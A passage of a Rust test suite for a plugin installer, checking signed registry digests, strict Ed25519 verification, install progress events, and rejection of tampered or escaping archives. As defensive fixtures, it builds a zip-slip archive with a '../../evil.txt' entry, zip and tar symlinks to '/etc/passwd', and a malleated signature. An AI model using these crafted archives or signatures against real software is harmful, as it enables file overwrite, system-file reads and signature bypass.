//! Signed plugin registry integrity (strict SHA-256 + Ed25519 `verify_strict`) and live
//! offline loopback install progress streaming tests (`EventBus` lifecycle + pre-write abort).

use std::collections::{BTreeMap, BTreeSet};
use std::fs;
use std::io::{Cursor, Write};
use std::path::{Path, PathBuf};

use domain::EventBus;
use flate2::Compression;
use flate2::write::GzEncoder;
use plugins::{
    ArtifactDownloadPolicy, EphemeralPluginDir, InstallError, InstallProgressEvent,
    InstallProgressStage, PluginManifest, PluginRegistry, RegistryError, RunnerError,
    build_tier2_run_argv, container_name_for, install_artifact_from_url_with_progress,
    render_and_gate_action_args, sha256_hex, validate_oci_image_digest, validate_registry_digests,
    validate_sha256_digest_strict, verify_and_load_signed_registry, verify_plugin_bundle,
    verify_plugin_collection,
};
use policy::{ActionRisk, ScopePolicy, SigningKeyPair};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpListener;

/// Ed25519 basepoint order `L = 2^252 + 27742317777372353535851937790883648493` (little-endian).
/// No trusted keys and unsigned content allowed: these tests are about the archive checks.
fn unsigned(sha256: &str) -> plugins::ExpectedArtifact<'_> {
    static NO_KEYS: std::sync::LazyLock<plugins::TrustRoots> =
        std::sync::LazyLock::new(plugins::TrustRoots::default);
    plugins::ExpectedArtifact {
        sha256,
        signature: None,
        check: plugins::ProvenanceCheck {
            trust: &NO_KEYS,
            unsigned: plugins::Unsigned::Allow,
        },
    }
}

const ED25519_ORDER_L_LE: [u8; 32] = [
    0xed, 0xd3, 0xf5, 0x5c, 0x1a, 0x63, 0x12, 0x58, 0xd6, 0x9c, 0xf7, 0xa2, 0xde, 0xf9, 0xde, 0x14,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x10,
];

fn add_le_32(a: &[u8; 32], b: &[u8; 32]) -> [u8; 32] {
    let mut out = [0_u8; 32];
    let mut carry: u16 = 0;
    for i in 0..32 {
        let sum = u16::from(a[i]) + u16::from(b[i]) + carry;
        out[i] = (sum & 0xff) as u8;
        carry = sum >> 8;
    }
    out
}

fn repo_root() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("../..")
}

fn build_valid_tar_gz(
    entry_path: &str,
    payload: &[u8],
) -> Result<Vec<u8>, Box<dyn std::error::Error>> {
    let mut out = Vec::new();
    {
        let enc = GzEncoder::new(&mut out, Compression::default());
        let mut tb = tar::Builder::new(enc);
        let mut hdr = tar::Header::new_gnu();
        hdr.set_size(payload.len() as u64);
        hdr.set_mode(0o755);
        hdr.set_cksum();
        tb.append_data(&mut hdr, entry_path, payload)?;
        tb.finish()?;
    }
    Ok(out)
}

/// A tier 1 bundle staged in a workspace, and its manifest with the program's https address
/// (the only kind a manifest may name) replaced by the loopback `url` serving it.
fn staged_tier1(
    ws: &Path,
    url: &str,
    sha256: &str,
) -> Result<
    (
        plugins::installer::IncomingInstall,
        plugins::PluginManifest,
        plugins::PluginManifest,
    ),
    Box<dyn std::error::Error>,
> {
    let bundle = ws.join("bundle");
    fs::create_dir_all(&bundle)?;
    fs::write(bundle.join("GUIDE.md"), "# Guide\n")?;
    fs::write(
        bundle.join("plugin.yaml"),
        format!(
            "apiVersion: penta/v1\nid: mock-tool\nname: Mock\nversion: 1.0.0\nsummary: A tool.\nlicense: MIT\nrisk: passive\nguide: GUIDE.md\nruntime:\n  tier: 1\n  network: none\n  binary:\n    entrypoint: mock-tool\n    artifacts:\n      {}:\n        url: https://example.com/mock-tool\n        sha256: \"{sha256}\"\nactions:\n  - name: scan\n    description: Scan.\n    risk: passive\n    args_template: []\n",
            plugins::current_platform_key()
        ),
    )?;
    let incoming = plugins::installer::stage_install(ws)?;
    let manifest = plugins::installer::stage_bundle_files(&incoming, &bundle)?;
    let mut served = manifest.clone();
    for artifact in served
        .runtime
        .binary
        .iter_mut()
        .flat_map(|b| b.artifacts.values_mut())
    {
        artifact.url = url.to_string();
    }
    Ok((incoming, manifest, served))
}

/// Folders under `<ws>/plugins`, staging ones included.
fn plugin_folders(ws: &Path) -> Vec<String> {
    let mut names: Vec<String> = fs::read_dir(ws.join("plugins"))
        .into_iter()
        .flatten()
        .flatten()
        .map(|e| e.file_name().to_string_lossy().into_owned())
        .collect();
    names.sort();
    names
}

#[tokio::test]
async fn an_install_publishes_the_program_its_manifest_pins()
-> Result<(), Box<dyn std::error::Error>> {
    use std::os::unix::fs::PermissionsExt;
    let mut archive = Vec::new();
    {
        let mut tb = tar::Builder::new(GzEncoder::new(&mut archive, Compression::default()));
        for (path, mode) in [
            ("tool-1.0/bin/mock-tool", 0o755),
            ("tool-1.0/bin/helper", 0o755),
            ("tool-1.0/README.md", 0o644),
        ] {
            let mut hdr = tar::Header::new_gnu();
            hdr.set_size(2);
            hdr.set_mode(mode);
            hdr.set_cksum();
            tb.append_data(&mut hdr, path, &b"hi"[..])?;
        }
        tb.finish()?;
    }
    let sha256 = sha256_hex(&archive);
    let (addr, server) = spawn_single_response_server(archive, "application/gzip", None).await?;
    let temp = EphemeralPluginDir::create(&std::env::temp_dir(), "fetch-program")?;
    let ws = fs::canonicalize(temp.path())?;
    // `.gzip` is how YARA-X names its tar archives.
    let (mut incoming, manifest, served) =
        staged_tier1(&ws, &format!("http://{addr}/mock-tool.gzip"), &sha256)?;
    let check = unsigned(&sha256).check;
    let loopback = ArtifactDownloadPolicy::allowing_loopback();
    plugins::installer::fetch_program(&ws, &mut incoming, &served, check, loopback).await?;
    let dir = plugins::installer::finalize_install(&ws, &incoming, &manifest, false, check)?;
    let _ = server.await;

    let program = plugins::installed_program(&dir, &manifest).ok_or("no program")?;
    assert_eq!(fs::read(&program)?, b"hi");
    let mode = |name: &str| -> std::io::Result<u32> {
        let file = dir.join("program/tool-1.0").join(name);
        Ok(fs::metadata(file)?.permissions().mode() & 0o111)
    };
    assert_ne!(mode("bin/mock-tool")?, 0);
    assert_ne!(mode("bin/helper")?, 0, "a program its entrypoint starts");
    assert_eq!(mode("README.md")?, 0);
    assert_eq!(plugin_folders(&ws), ["mock-tool"]);
    Ok(())
}

#[tokio::test]
async fn a_program_with_other_bytes_or_a_refused_bundle_installs_nothing()
-> Result<(), Box<dyn std::error::Error>> {
    let temp = EphemeralPluginDir::create(&std::env::temp_dir(), "fetch-program-bad")?;
    let ws = fs::canonicalize(temp.path())?;
    let loopback = ArtifactDownloadPolicy::allowing_loopback();
    let pinned = sha256_hex(b"the pinned program");
    let (addr, server) =
        spawn_single_response_server(b"other bytes".to_vec(), "application/octet-stream", None)
            .await?;
    let url = format!("http://{addr}/mock-tool");

    // Unsigned and not allowed: refused before anything is fetched.
    let (mut incoming, _, served) = staged_tier1(&ws, &url, &pinned)?;
    let allow = unsigned(&pinned).check;
    let refuse = plugins::ProvenanceCheck {
        trust: allow.trust,
        unsigned: plugins::Unsigned::Refuse,
    };
    let refused =
        plugins::installer::fetch_program(&ws, &mut incoming, &served, refuse, loopback).await;
    assert!(
        matches!(refused, Err(InstallError::Provenance(_))),
        "{refused:?}"
    );
    assert!(
        !server.is_finished(),
        "the refused bundle was still fetched"
    );

    let wrong =
        plugins::installer::fetch_program(&ws, &mut incoming, &served, allow, loopback).await;
    assert!(matches!(wrong, Err(InstallError::Checksum(_))), "{wrong:?}");
    let _ = server.await;
    plugins::installer::discard_incoming(&ws, &incoming);
    assert!(plugin_folders(&ws).is_empty());
    Ok(())
}

fn build_zip_with_zip_slip() -> Result<Vec<u8>, Box<dyn std::error::Error>> {
    let mut buf = Cursor::new(Vec::new());
    {
        let mut zw = zip::ZipWriter::new(&mut buf);
        zw.start_file("bin/benign.txt", zip::write::SimpleFileOptions::default())?;
        zw.write_all(b"should-never-hit-dest")?;
        zw.start_file("../../evil.txt", zip::write::SimpleFileOptions::default())?;
        zw.write_all(b"zip-slip-escape")?;
        zw.finish()?;
    }
    Ok(buf.into_inner())
}

fn build_zip_with_symlink() -> Result<Vec<u8>, Box<dyn std::error::Error>> {
    let mut buf = Cursor::new(Vec::new());
    {
        let mut zw = zip::ZipWriter::new(&mut buf);
        zw.add_symlink(
            "mock-tool",
            "/etc/passwd",
            zip::write::SimpleFileOptions::default(),
        )?;
        zw.finish()?;
    }
    Ok(buf.into_inner())
}

fn build_tar_gz_with_symlink() -> Result<Vec<u8>, Box<dyn std::error::Error>> {
    let mut out = Vec::new();
    {
        let enc = GzEncoder::new(&mut out, Compression::default());
        let mut tb = tar::Builder::new(enc);
        let mut hdr = tar::Header::new_gnu();
        hdr.set_entry_type(tar::EntryType::Symlink);
        hdr.set_size(0);
        hdr.set_mode(0o777);
        tb.append_link(&mut hdr, "mock-tool", "/etc/passwd")?;
        tb.finish()?;
    }
    Ok(out)
}

fn collect_progress_events(bus: &EventBus, plugin_id: &str) -> Vec<InstallProgressStage> {
    bus.snapshot()
        .iter()
        .filter_map(InstallProgressEvent::from_workspace_event)
        .filter(|ev| ev.plugin_id == plugin_id)
        .map(|ev| ev.stage)
        .collect()
}

async fn spawn_single_response_server(
    body: Vec<u8>,
    content_type: &'static str,
    chunk_size: Option<usize>,
) -> Result<(std::net::SocketAddr, tokio::task::JoinHandle<()>), Box<dyn std::error::Error>> {
    let listener = TcpListener::bind("127.0.0.1:0").await?;
    let addr = listener.local_addr()?;
    let handle = tokio::spawn(async move {
        if let Ok((mut sock, _)) = listener.accept().await {
            let mut req_buf = [0_u8; 1024];
            let _ = sock.read(&mut req_buf).await;
            let header = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: {content_type}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                body.len()
            );
            let _ = sock.write_all(header.as_bytes()).await;
            if let Some(size) = chunk_size {
                for chunk in body.chunks(size.max(1)) {
                    let _ = sock.write_all(chunk).await;
                    let _ = sock.flush().await;
                    tokio::task::yield_now().await;
                }
            } else {
                let _ = sock.write_all(&body).await;
            }
        }
    });
    Ok((addr, handle))
}

#[test]
fn shipped_registry_entries_pass_strict_sha256_and_match_repo_files()
-> Result<(), Box<dyn std::error::Error>> {
    let root = repo_root();
    let reg_path = root.join("registry/registry.json");
    let reg = PluginRegistry::load(&reg_path)?;
    assert!(!reg.plugins.is_empty());

    validate_registry_digests(&reg)?;

    for entry in &reg.plugins {
        let manifest_path = root.join(&entry.manifest_path);
        let manifest_bytes = fs::read(&manifest_path)?;
        let actual_manifest_sha = sha256_hex(&manifest_bytes);
        assert_eq!(
            entry.manifest_sha256.as_deref(),
            Some(actual_manifest_sha.as_str()),
            "registry entry '{}' manifest_sha256 must match exact file bytes of {}",
            entry.id,
            entry.manifest_path
        );

        let bundle_dir = manifest_path
            .parent()
            .ok_or_else(|| format!("manifest '{}' has no parent dir", entry.manifest_path))?;
        let bundle_report = verify_plugin_bundle(bundle_dir);
        assert!(
            bundle_report.passed,
            "bundle '{}' failed conformance: {:?}",
            entry.id, bundle_report.issues
        );
        assert_eq!(
            entry.bundle_sha256.as_deref(),
            bundle_report.bundle_sha256.as_deref(),
            "registry entry '{}' bundle_sha256 must match deterministic conformance bundle hash",
            entry.id
        );
    }
    Ok(())
}

#[test]
fn strict_digest_and_oci_validation_rejects_placeholders_uppercase_and_malformed() {
    let valid_sha = "3548f431ddbde0018bc23e53208e3bbbdbf9a9379b093bdccf91a7c607cbad91";
    assert!(validate_sha256_digest_strict(valid_sha).is_ok());
    assert!(
        validate_oci_image_digest(&format!(
            "ghcr.io/penta-plugins/playwright@sha256:{valid_sha}"
        ))
        .is_ok()
    );

    let bad_digests = [
        "",
        "   ",
        "deadbeef",
        "REPLACE_WITH_VERIFIED_SHA256",
        "TODO",
        &valid_sha.to_ascii_uppercase(),
        &format!(" {valid_sha} "),
        &format!("sha256:{valid_sha}"),
        &"0".repeat(64),
        &"1".repeat(64),
        &"a".repeat(64),
        &"f".repeat(64),
        "0000000000000000000000000000000000000000000000000000000000000001",
        "0000000000000000000000000000000000000000000000000000000000000010",
        "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
        "3548f431ddbde0018bc23e53208e3bbbdbf9a9379b093bdccf91a7c607cbad9g",
    ];
    for bad in bad_digests {
        assert!(
            matches!(
                validate_sha256_digest_strict(bad),
                Err(RegistryError::InvalidDigest(_))
            ),
            "expected validate_sha256_digest_strict to reject '{bad}'"
        );
    }

    let bad_oci = [
        "ghcr.io/penta-plugins/playwright:latest",
        "@sha256:3548f431ddbde0018bc23e53208e3bbbdbf9a9379b093bdccf91a7c607cbad91",
        "ghcr.io/penta-plugins/playwright@sha256:0000000000000000000000000000000000000000000000000000000000000006",
        "ghcr.io/penta-plugins/playwright@sha256:3548F431DDBDE0018BC23E53208E3BBBDBF9A9379B093BDCCF91A7C607CBAD91",
        "ghcr.io/penta-plugins/playwright@sha256:not-hex",
    ];
    for img in bad_oci {
        assert!(
            matches!(
                validate_oci_image_digest(img),
                Err(RegistryError::InvalidDigest(_))
            ),
            "expected validate_oci_image_digest to reject '{img}'"
        );
    }
}

#[test]
fn canonical_and_raw_ed25519_verification_fail_closed_on_tamper_wrong_key_malleability_and_bad_digest()
-> Result<(), Box<dyn std::error::Error>> {
    let root = repo_root();
    let raw_reg = fs::read(root.join("registry/registry.json"))?;
    let reg = PluginRegistry::load(root.join("registry/registry.json"))?;

    let kp = SigningKeyPair::generate();
    let wrong_kp = SigningKeyPair::generate();

    // 1. Canonical signature succeeds and survives JSON formatting / whitespace differences
    let canonical_sig = reg.sign_canonical(&kp)?;
    reg.verify_canonical_signature(&kp.public_key_hex(), &canonical_sig)?;
    let compact_json = serde_json::to_vec(&reg)?;
    let verified_compact = PluginRegistry::from_canonical_signed_json(
        &compact_json,
        &kp.public_key_hex(),
        &canonical_sig,
    )?;
    assert_eq!(verified_compact.plugins.len(), reg.plugins.len());

    // 2. Wrong Ed25519 key fails closed
    assert!(matches!(
        reg.verify_canonical_signature(&wrong_kp.public_key_hex(), &canonical_sig),
        Err(RegistryError::InvalidSignature(_))
    ));

    // 3. Tampered registry metadata fails closed
    let mut tampered = reg.clone();
    tampered.plugins[0].version = "9.9.9-tampered".to_string();
    assert!(matches!(
        tampered.verify_canonical_signature(&kp.public_key_hex(), &canonical_sig),
        Err(RegistryError::InvalidSignature(_))
    ));

    // 4. Malleable Ed25519 (R, S + L) signature fails `verify_strict`
    let mut raw_sig = hex::decode(&canonical_sig)?;
    let s_orig: [u8; 32] = raw_sig[32..64].try_into()?;
    let s_malleated = add_le_32(&s_orig, &ED25519_ORDER_L_LE);
    raw_sig[32..64].copy_from_slice(&s_malleated);
    let malleated_sig = hex::encode(raw_sig);
    assert!(matches!(
        reg.verify_canonical_signature(&kp.public_key_hex(), &malleated_sig),
        Err(RegistryError::InvalidSignature(_))
    ));

    // 5. Even a validly signed raw JSON registry with a placeholder digest fails closed
    let mut placeholder_reg = reg.clone();
    placeholder_reg.plugins[0].manifest_sha256 =
        Some("0000000000000000000000000000000000000000000000000000000000000001".to_string());
    let bad_raw = serde_json::to_vec(&placeholder_reg)?;
    let bad_raw_sig = kp.sign_hex(&bad_raw);
    assert!(matches!(
        verify_and_load_signed_registry(&bad_raw, &kp.public_key_hex(), &bad_raw_sig),
        Err(InstallError::Checksum(RegistryError::InvalidDigest(_)))
    ));

    // 6. Missing digest fails closed
    let mut missing_reg = reg.clone();
    missing_reg.plugins[0].manifest_sha256 = None;
    assert!(matches!(
        validate_registry_digests(&missing_reg),
        Err(RegistryError::InvalidDigest(_))
    ));

    // 7. Raw signed shipped registry succeeds, tampered raw fails closed
    let raw_sig_hex = kp.sign_hex(&raw_reg);
    let loaded = verify_and_load_signed_registry(&raw_reg, &kp.public_key_hex(), &raw_sig_hex)?;
    assert_eq!(loaded.plugins.len(), reg.plugins.len());
    let mut tampered_raw = raw_reg;
    tampered_raw.push(b'\n');
    assert!(matches!(
        verify_and_load_signed_registry(&tampered_raw, &kp.public_key_hex(), &raw_sig_hex),
        Err(InstallError::Signature(_))
    ));

    Ok(())
}

#[tokio::test]
async fn live_loopback_valid_download_emits_ordered_progress_and_extracts_verified_binary()
-> Result<(), Box<dyn std::error::Error>> {
    let payload = b"#!/bin/sh\necho verified-plugin\n";
    let archive = build_valid_tar_gz("bin/mock-tool", payload)?;
    let expected_sha = sha256_hex(&archive);
    let archive_len = archive.len() as u64;

    let (addr, server) =
        spawn_single_response_server(archive, "application/gzip", Some(64)).await?;

    let bus = EventBus::new();
    let mut rx = bus.subscribe();
    let temp = EphemeralPluginDir::create(&std::env::temp_dir(), "reg-digest-valid")?;
    let install_dir = temp.path().join("installed-tool");

    let installed = install_artifact_from_url_with_progress(
        "httpx",
        &format!("http://{addr}/releases/mock-tool.tar.gz"),
        unsigned(&expected_sha),
        &install_dir,
        "mock-tool",
        ArtifactDownloadPolicy::allowing_loopback(),
        Some(&bus),
    )
    .await?;

    let _ = server.await;
    assert!(installed.entrypoint_path.is_file());
    assert_eq!(fs::read(&installed.entrypoint_path)?, payload);
    assert_eq!(installed.sha256, expected_sha);

    // Drain broadcast receiver to verify live streaming delivery order.
    let mut streamed = Vec::new();
    while let Ok(ev) = rx.try_recv() {
        if let Some(progress) = InstallProgressEvent::from_workspace_event(&ev) {
            assert_eq!(progress.plugin_id, "httpx");
            streamed.push(progress.stage);
        }
    }

    let snapshot_stages = collect_progress_events(&bus, "httpx");
    assert_eq!(streamed, snapshot_stages);
    assert!(
        streamed.len() >= 4,
        "expected Downloading -> VerifyingSha256 -> Extracting -> Ready, got {streamed:?}"
    );

    // Verify strict stage ordering: one or more Downloading, then VerifyingSha256, Extracting, Ready.
    let n = streamed.len();
    assert_eq!(streamed[n - 3], InstallProgressStage::VerifyingSha256);
    assert_eq!(streamed[n - 2], InstallProgressStage::Extracting);
    assert_eq!(streamed[n - 1], InstallProgressStage::Ready);
    for stage in &streamed[..n - 3] {
        assert!(
            matches!(stage, InstallProgressStage::Downloading { .. }),
            "expected Downloading before VerifyingSha256, got {stage:?}"
        );
    }
    assert!(matches!(
        streamed[n - 4],
        InstallProgressStage::Downloading {
            bytes_downloaded,
            total_bytes: Some(total),
        } if bytes_downloaded == archive_len && total == archive_len
    ));

    Ok(())
}

#[tokio::test]
async fn live_loopback_tampered_sha256_aborts_before_disk_write_and_emits_failed()
-> Result<(), Box<dyn std::error::Error>> {
    let legitimate = build_valid_tar_gz("bin/mock-tool", b"#!/bin/sh\necho good\n")?;
    let expected_sha = sha256_hex(&legitimate);
    let tampered = build_valid_tar_gz("bin/mock-tool", b"#!/bin/sh\necho TAMPERED\n")?;

    // Case 1: target install directory does not yet exist -> must NOT be created!
    let (addr1, server1) =
        spawn_single_response_server(tampered.clone(), "application/gzip", None).await?;
    let bus1 = EventBus::new();
    let temp1 = EphemeralPluginDir::create(&std::env::temp_dir(), "reg-digest-tamper-new")?;
    let install_dir1 = temp1.path().join("must-not-exist");

    let res1 = install_artifact_from_url_with_progress(
        "nuclei",
        &format!("http://{addr1}/releases/nuclei.tar.gz"),
        unsigned(&expected_sha),
        &install_dir1,
        "mock-tool",
        ArtifactDownloadPolicy::allowing_loopback(),
        Some(&bus1),
    )
    .await;
    let _ = server1.await;

    assert!(matches!(
        res1,
        Err(InstallError::Checksum(
            RegistryError::ChecksumMismatch { .. }
        ))
    ));
    assert!(
        !install_dir1.exists(),
        "tampered download must abort before creating or writing to target install dir"
    );

    let stages1 = collect_progress_events(&bus1, "nuclei");
    assert!(
        stages1
            .iter()
            .any(|s| matches!(s, InstallProgressStage::Downloading { .. }))
    );
    assert!(
        stages1
            .iter()
            .any(|s| matches!(s, InstallProgressStage::VerifyingSha256))
    );
    assert!(
        !stages1.iter().any(|s| matches!(
            s,
            InstallProgressStage::Extracting | InstallProgressStage::Ready
        )),
        "tampered download must never reach Extracting or Ready: {stages1:?}"
    );
    assert!(
        matches!(stages1.last(), Some(InstallProgressStage::Failed { reason }) if reason.contains("SHA-256")),
        "expected Failed stage with SHA-256 reason, got {stages1:?}"
    );

    // Case 2: pre-existing empty target directory must remain completely empty!
    let (addr2, server2) = spawn_single_response_server(tampered, "application/gzip", None).await?;
    let bus2 = EventBus::new();
    let temp2 = EphemeralPluginDir::create(&std::env::temp_dir(), "reg-digest-tamper-empty")?;
    let install_dir2 = temp2.path().join("existing-empty");
    fs::create_dir_all(&install_dir2)?;

    let res2 = install_artifact_from_url_with_progress(
        "nuclei",
        &format!("http://{addr2}/releases/nuclei.tar.gz"),
        unsigned(&expected_sha),
        &install_dir2,
        "mock-tool",
        ArtifactDownloadPolicy::allowing_loopback(),
        Some(&bus2),
    )
    .await;
    let _ = server2.await;

    assert!(matches!(
        res2,
        Err(InstallError::Checksum(
            RegistryError::ChecksumMismatch { .. }
        ))
    ));
    assert_eq!(
        fs::read_dir(&install_dir2)?.count(),
        0,
        "pre-existing target dir must remain untouched on tampered SHA-256"
    );
    assert!(matches!(
        collect_progress_events(&bus2, "nuclei").last(),
        Some(InstallProgressStage::Failed { .. })
    ));

    Ok(())
}

#[tokio::test]
async fn live_loopback_zip_slip_and_symlink_archives_are_rejected_without_touching_dest_and_emit_failed()
-> Result<(), Box<dyn std::error::Error>> {
    let cases: Vec<(&str, &str, &str, Vec<u8>)> = vec![
        (
            "zip-slip",
            "/evil.zip",
            "application/zip",
            build_zip_with_zip_slip()?,
        ),
        (
            "zip-symlink",
            "/sym.zip",
            "application/zip",
            build_zip_with_symlink()?,
        ),
        (
            "tar-symlink",
            "/sym.tar.gz",
            "application/gzip",
            build_tar_gz_with_symlink()?,
        ),
    ];

    for (plugin_id, path, content_type, archive_bytes) in cases {
        let valid_sha = sha256_hex(&archive_bytes);
        let (addr, server) =
            spawn_single_response_server(archive_bytes, content_type, None).await?;
        let bus = EventBus::new();
        let temp = EphemeralPluginDir::create(&std::env::temp_dir(), "reg-digest-escape")?;
        let install_dir = temp.path().join("nested").join("dest");

        let res = install_artifact_from_url_with_progress(
            plugin_id,
            &format!("http://{addr}{path}"),
            unsigned(&valid_sha),
            &install_dir,
            "mock-tool",
            ArtifactDownloadPolicy::allowing_loopback(),
            Some(&bus),
        )
        .await;
        let _ = server.await;

        assert!(
            matches!(res, Err(InstallError::ArchiveEscape(_))),
            "case '{plugin_id}' must fail with ArchiveEscape, got {res:?}"
        );
        assert!(
            !install_dir.exists(),
            "case '{plugin_id}' must leave destination dir untouched (staged extraction failed)"
        );
        assert!(
            !temp.path().join("evil.txt").exists(),
            "case '{plugin_id}' must never write zip-slip target outside dest"
        );

        let stages = collect_progress_events(&bus, plugin_id);
        assert!(
            stages
                .iter()
                .any(|s| matches!(s, InstallProgressStage::Extracting)),
            "case '{plugin_id}' should enter Extracting before rejecting archive: {stages:?}"
        );
        assert!(
            !stages
                .iter()
                .any(|s| matches!(s, InstallProgressStage::Ready)),
            "case '{plugin_id}' must never emit Ready: {stages:?}"
        );
        assert!(
            matches!(stages.last(), Some(InstallProgressStage::Failed { .. })),
            "case '{plugin_id}' must terminate with Failed on EventBus: {stages:?}"
        );
    }

    Ok(())
}

#[test]
fn track7_policy_as_code_plugins_pass_conformance_digests_sandbox_and_passive_lock()
-> Result<(), Box<dyn std::error::Error>> {
    const TRACK7_PLUGINS: [&str; 3] = ["opa", "kyverno", "terraform-sec"];

    let root = repo_root();
    let examples_dir = root.join("examples/plugins");
    let registry_path = root.join("registry/registry.json");

    let registry = PluginRegistry::load(&registry_path)?;
    validate_registry_digests(&registry)?;
    assert_eq!(registry.plugins.len(), 35);
    assert_eq!(registry.plugins_in_suite("infra-ad-cloud").len(), 5);

    // Preserve single-match tech suggestions across existing suites.
    assert_eq!(registry.suggest_by_tech("mcp").len(), 1);
    assert_eq!(registry.suggest_by_tech("kubernetes").len(), 1);
    assert_eq!(registry.suggest_by_tech("android").len(), 1);
    assert_eq!(registry.suggest_by_tech("firmware").len(), 1);
    assert_eq!(registry.suggest_by_tech("jwt").len(), 1);

    // Track 7 tech tags route to the new Policy-as-Code plugins.
    assert_eq!(registry.suggest_by_tech("opa").len(), 1);
    assert_eq!(registry.suggest_by_tech("rego").len(), 1);
    assert_eq!(registry.suggest_by_tech("kyverno").len(), 1);
    assert_eq!(registry.suggest_by_tech("k8s-admission").len(), 1);
    assert_eq!(registry.suggest_by_tech("hcl").len(), 1);

    // Collect OCI digests from all other shipped Tier-2 plugins so Track 7 digests are globally unique.
    let new_ids: BTreeSet<&str> = TRACK7_PLUGINS.into_iter().collect();
    let mut seen_oci_digests = BTreeSet::new();
    for entry in &registry.plugins {
        if new_ids.contains(entry.id.as_str()) {
            continue;
        }
        let manifest_path = root.join(&entry.manifest_path);
        let bundle_dir = manifest_path
            .parent()
            .ok_or_else(|| format!("manifest '{}' has no parent dir", entry.manifest_path))?;
        let (manifest, _) = PluginManifest::load_from_dir(bundle_dir)?;
        if let Some(container) = &manifest.runtime.container
            && let Some((_, digest)) = container.image.split_once("@sha256:")
        {
            seen_oci_digests.insert(digest.to_string());
        }
    }

    let ws = EphemeralPluginDir::create(&std::env::temp_dir(), "track7-pac-sandbox")?;
    let active_policy = ScopePolicy::new(vec!["127.0.0.1".to_string()], vec![], true);
    let locked_policy =
        ScopePolicy::new(vec!["127.0.0.1".to_string()], vec![], true).with_passive_only_lock(true);

    let sample_actions = |plugin_id: &str| -> Vec<(&'static str, BTreeMap<String, String>)> {
        match plugin_id {
            "opa" => vec![
                (
                    "eval_policy",
                    BTreeMap::from([
                        (
                            "policy_path".to_string(),
                            "/workspace/policies/cloud".to_string(),
                        ),
                        (
                            "input_path".to_string(),
                            "/workspace/tfplan.json".to_string(),
                        ),
                        ("query".to_string(), "data.cloud.deny".to_string()),
                    ]),
                ),
                (
                    "check_policies",
                    BTreeMap::from([(
                        "policy_path".to_string(),
                        "/workspace/policies/cloud".to_string(),
                    )]),
                ),
            ],
            "kyverno" => vec![
                (
                    "apply_policies",
                    BTreeMap::from([
                        (
                            "policy_path".to_string(),
                            "/workspace/policies/kyverno".to_string(),
                        ),
                        (
                            "resource_path".to_string(),
                            "/workspace/k8s/manifests".to_string(),
                        ),
                    ]),
                ),
                (
                    "test_policies",
                    BTreeMap::from([(
                        "test_dir".to_string(),
                        "/workspace/policies/kyverno-tests".to_string(),
                    )]),
                ),
            ],
            "terraform-sec" => vec![
                (
                    "scan_hcl",
                    BTreeMap::from([(
                        "repo_path".to_string(),
                        "/workspace/infra/terraform".to_string(),
                    )]),
                ),
                (
                    "scan_json",
                    BTreeMap::from([(
                        "repo_path".to_string(),
                        "/workspace/infra/terraform".to_string(),
                    )]),
                ),
            ],
            _ => Vec::new(),
        }
    };

    for plugin_id in TRACK7_PLUGINS {
        let bundle_dir = examples_dir.join(plugin_id);
        let report_a = verify_plugin_bundle(&bundle_dir);
        let report_b = verify_plugin_bundle(&bundle_dir);

        assert!(
            report_a.passed && report_a.issues.is_empty(),
            "plugin '{plugin_id}' must pass conformance with 0 errors and 0 warnings, got {:?}",
            report_a.issues
        );
        assert_eq!(report_a.plugin_id.as_deref(), Some(plugin_id));
        assert_eq!(report_a.bundle_sha256, report_b.bundle_sha256);

        let (manifest, guide) = PluginManifest::load_from_dir(&bundle_dir)?;
        manifest.validate()?;
        assert_eq!(manifest.suite.as_deref(), Some("infra-ad-cloud"));
        assert_eq!(manifest.risk, ActionRisk::Passive);
        assert_eq!(manifest.runtime.tier, 2);
        assert!(manifest.runtime.ephemeral_supported);
        assert_eq!(manifest.runtime.network, "none");
        assert_eq!(manifest.runtime.filesystem, "workspace_ro");
        assert!(
            !manifest
                .suggest_when
                .tech
                .iter()
                .any(|t| t.eq_ignore_ascii_case("kubernetes")),
            "plugin '{plugin_id}' must not declare 'kubernetes' in suggest_when.tech"
        );

        let container = manifest
            .runtime
            .container
            .as_ref()
            .ok_or_else(|| format!("plugin '{plugin_id}' missing runtime.container"))?;
        assert!(
            !container.image.starts_with("ghcr.io/penta-plugins/"),
            "'{plugin_id}' pins an image nobody can pull: {}",
            container.image
        );
        validate_oci_image_digest(&container.image)?;
        let (_, digest) = container
            .image
            .split_once("@sha256:")
            .ok_or_else(|| format!("plugin '{plugin_id}' missing @sha256: digest"))?;
        assert!(
            seen_oci_digests.insert(digest.to_string()),
            "duplicate OCI digest '{digest}' detected for '{plugin_id}'"
        );

        let container_argv = build_tier2_run_argv(
            &manifest,
            &["--version".to_string()],
            ws.path(),
            ws.path(),
            &container_name_for(&manifest.id, "check"),
        )?;
        for flag in [
            "--rm",
            "--cap-drop=ALL",
            "--read-only",
            "--network=none",
            "--security-opt=no-new-privileges:true",
            "--ipc=none",
        ] {
            assert!(
                container_argv.contains(&flag.to_string()),
                "plugin '{plugin_id}' container argv missing '{flag}'"
            );
        }

        for marker in [
            "**Tier:**",
            "**Risk:**",
            "## What It Does",
            "## When to Use",
            "## Common Flags",
            "## Scoped Example",
            "```",
        ] {
            assert!(
                guide.contains(marker),
                "plugin '{plugin_id}' GUIDE.md missing marker '{marker}'"
            );
        }

        let reg_entry = registry
            .plugins
            .iter()
            .find(|p| p.id == plugin_id)
            .ok_or_else(|| format!("registry missing entry for '{plugin_id}'"))?;
        let manifest_bytes = fs::read(bundle_dir.join("plugin.yaml"))?;
        assert_eq!(
            reg_entry.manifest_sha256.as_deref(),
            Some(sha256_hex(&manifest_bytes).as_str())
        );
        assert_eq!(
            reg_entry.bundle_sha256.as_deref(),
            report_a.bundle_sha256.as_deref()
        );

        let actions = sample_actions(plugin_id);
        assert_eq!(actions.len(), manifest.actions.len());
        for (action_name, params) in actions {
            let action = manifest
                .actions
                .iter()
                .find(|a| a.name == action_name)
                .ok_or_else(|| format!("missing action '{action_name}' on '{plugin_id}'"))?;
            let sep_pos = action
                .args_template
                .iter()
                .position(|tok| tok == "--")
                .ok_or_else(|| {
                    format!("expected '--' option separator in '{plugin_id}::{action_name}'")
                })?;
